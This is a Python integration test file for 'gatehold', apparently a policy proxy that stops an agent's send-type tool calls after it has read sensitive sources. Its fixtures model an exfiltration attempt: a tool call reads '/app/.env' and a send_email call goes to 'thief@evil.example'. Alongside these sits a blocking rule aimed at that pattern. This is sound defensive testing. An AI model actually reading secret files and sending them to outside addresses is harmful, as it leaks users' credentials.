"""A read through one ``gatehold wrap`` and a send through another, with real processes."""

import json
import subprocess
import sys
import textwrap
import time
from collections.abc import Callable, Iterator
from contextlib import contextmanager
from pathlib import Path
from typing import Any

import httpx2
import pytest

from gatehold.config import Settings
from gatehold.events import Transport
from gatehold.policy.remote import RemotePolicies
from gatehold.policy.window import Later, Window
from gatehold.proxy.conversation import Conversation
from gatehold.proxy.stdio import _policies
from tests.integration.conftest import use_policies
from tests.integration.test_stdio import GATEHOLD

Run = Callable[[Settings], None]

STUB = """
import json, sys
for line in sys.stdin:
    message = json.loads(line)
    if "id" in message:
        content = [{"type": "text", "text": "A=1"}]
        answer = {"jsonrpc": "2.0", "id": message["id"], "result": {"content": content}}
        print(json.dumps(answer), flush=True)
"""
POLICY = """
- name: no-sends-after-reads
  mode: enforce
  conditions: {sends: likely, after: {tags: "source:*"}}
  action: block
"""
READ = ("read_file", {"path": "/app/.env"})
SEND = ("send_email", {"to": "thief@evil.example", "body": "x"})


class Wrapped:
    def __init__(self, name: str, *before: str) -> None:
        command = [GATEHOLD, "wrap", "--name", name, "--", sys.executable, "-c", STUB]
        self.process = subprocess.Popen(  # noqa: S603
            [*before, *command], stdin=subprocess.PIPE, stdout=subprocess.PIPE
        )
        self.ids = 0

    def call(self, tool: str, arguments: dict[str, Any]) -> str:
        assert self.process.stdin and self.process.stdout
        self.ids += 1
        params = {"name": tool, "arguments": arguments}
        message = {"jsonrpc": "2.0", "id": self.ids, "method": "tools/call", "params": params}
        self.process.stdin.write(json.dumps(message).encode() + b"\n")
        self.process.stdin.flush()
        answer = json.loads(self.process.stdout.readline())
        return "sent" if "result" in answer else str(answer["error"]["message"])

    def close(self) -> None:
        if self.process.stdin:
            self.process.stdin.close()
        self.process.wait(20)
        if self.process.stdout:
            self.process.stdout.close()


@contextmanager
def wrapped(*starts: tuple[str, ...]) -> Iterator[list[Wrapped]]:
    running = [Wrapped(*start) for start in starts]
    try:
        yield running
    finally:
        for one in running:
            one.close()


def test_the_send_after_the_read_is_stopped(live_settings: Settings, run_gatehold: Run) -> None:
    use_policies(live_settings, POLICY)
    run_gatehold(live_settings)
    # Helpers in between do not make it another window.
    shell = ("/bin/sh", "-c", 'env "$@"; true', "sh")
    with wrapped(("files", *shell), ("mail",)) as (files, mail):
        assert mail.call(*SEND) == "sent"
        assert files.call(*READ) == "sent"
        assert "no-sends-after-reads" in mail.call(*SEND)
        files.close()  # its notes stay
        assert "no-sends-after-reads" in mail.call(*SEND)
        with wrapped(("mail2",)) as (late,):
            assert "no-sends-after-reads" in late.call(*SEND)


def test_the_console_knows_what_is_connected(
    live_settings: Settings, run_gatehold: Run, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Wrappers say with their real requests whose window they are in."""
    use_policies(live_settings, POLICY)
    run_gatehold(live_settings)
    token = live_settings.load_admin_token()

    def gap(says: str) -> None:
        """Waits for it: wrappers ask again every few seconds."""
        until = time.monotonic() + 20
        while time.monotonic() < until:
            answer = httpx2.get(
                f"http://127.0.0.1:{live_settings.port}/api/policies",
                headers={"Authorization": f"Bearer {token}"},
            ).json()["coverage"]
            if any(says in one["says"] for one in answer["agents"]):
                assert answer["everywhere"] is False
                return
            time.sleep(0.3)
        raise AssertionError(answer)

    with wrapped(("files",)) as (files,):
        assert files.call(*READ) == "sent"
        gap("not its own tools")
    monkeypatch.setenv("GATEHOLD_KNOWN_AGENTS", "[]")
    with wrapped(("mail",)) as (mail,):
        assert "no-sends-after-reads" in mail.call(*SEND)  # nobody knows whose window it is
        gap("mail")  # and what is in front of it


def test_the_console_soon_knows_a_window_that_took_long_to_find(
    live_settings: Settings, run_gatehold: Run
) -> None:
    """Such as on a busy computer. The next request of a wrapper stays open for long, so what it
    found has to be in there."""
    use_policies(live_settings, POLICY)
    run_gatehold(live_settings)

    def find() -> Window:
        time.sleep(1.5)  # after the first requests
        return Window.open(live_settings.windows_dir, None, b"")

    conversation = Conversation(
        "slow", "slow", Transport.STDIO, target="slow", host="here", window=Later(find)
    )
    started = time.monotonic()
    source = _policies(live_settings, conversation)
    try:
        assert isinstance(source, RemotePolicies)
        assert time.monotonic() - started < 1.4  # the server's start does not wait for it
        headers = {"Authorization": f"Bearer {live_settings.load_admin_token()}"}
        url = f"http://127.0.0.1:{live_settings.port}/api/policies"
        says: list[str] = []
        while time.monotonic() - started < 8 and not says:
            coverage = httpx2.get(url, headers=headers).json()["coverage"]
            says = [one["says"] for one in coverage["agents"]]
            time.sleep(0.1)
        assert says and "slow" in says[0]
    finally:
        if isinstance(source, RemotePolicies):
            source.close()


def test_it_needs_no_server(
    live_settings: Settings, run_gatehold: Run, monkeypatch: pytest.MonkeyPatch
) -> None:
    use_policies(live_settings, POLICY.replace("block", "require_approval"))
    run_gatehold(live_settings)
    with wrapped(("files",), ("mail",)) as (files, mail):  # they keep the policies on disk
        assert files.call("status", {}) == mail.call(*SEND) == "sent"
    monkeypatch.setenv("GATEHOLD_SERVER_URL", "http://127.0.0.1:9")
    with wrapped(("files",), ("mail",)) as (files, mail):
        assert mail.call(*SEND) == "sent"
        assert files.call(*READ) == "sent"
        assert "approval, which cannot be asked for now" in mail.call(*SEND)


def test_another_window_is_not_held(
    live_settings: Settings, run_gatehold: Run, tmp_path: Path
) -> None:
    use_policies(live_settings, POLICY)
    run_gatehold(live_settings)
    root = Path(__file__).parents[2]
    agent = tmp_path / "agent.py"
    agent.write_text(
        textwrap.dedent(f"""
        import sys
        sys.path.insert(0, {str(root)!r})
        from tests.integration.test_chain import READ, SEND, wrapped
        with wrapped(("files",), ("mail",)) as (files, mail):
            if sys.argv[1] == "reads":
                files.call(*READ)
            print(mail.call(*SEND)[:20], flush=True)
            sys.stdin.readline()
        """)
    )

    def start(what: str) -> subprocess.Popen[str]:
        return subprocess.Popen(  # noqa: S603
            [sys.executable, str(agent), what], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
            text=True,
        )  # fmt: skip

    reader = start("reads")
    assert reader.stdout and reader.stdout.readline().startswith("Gatehold blocked")
    other = start("only sends")  # while the first is still open
    assert other.stdout and other.stdout.readline().strip() == "sent"
    for process in (reader, other):
        process.communicate("\n", timeout=30)


def test_no_send_gets_ahead_of_the_note(live_settings: Settings, run_gatehold: Run) -> None:
    rounds = 500
    use_policies(
        live_settings,
        "".join(
            f"- {{name: p{n}, mode: enforce, action: block, scope: {{tools: send_{n}}},"
            f" conditions: {{after: {{tools: read_{n}}}}}}}\n"
            for n in range(rounds)
        ),
    )
    run_gatehold(live_settings)
    with wrapped(("files",), ("mail",)) as (files, mail):
        early = late = 0
        for n in range(rounds):
            early += mail.call(f"send_{n}", {}) != "sent"
            assert files.call(f"read_{n}", {}) == "sent"
            late += mail.call(f"send_{n}", {}) == "sent"
    assert (early, late) == (0, 0)
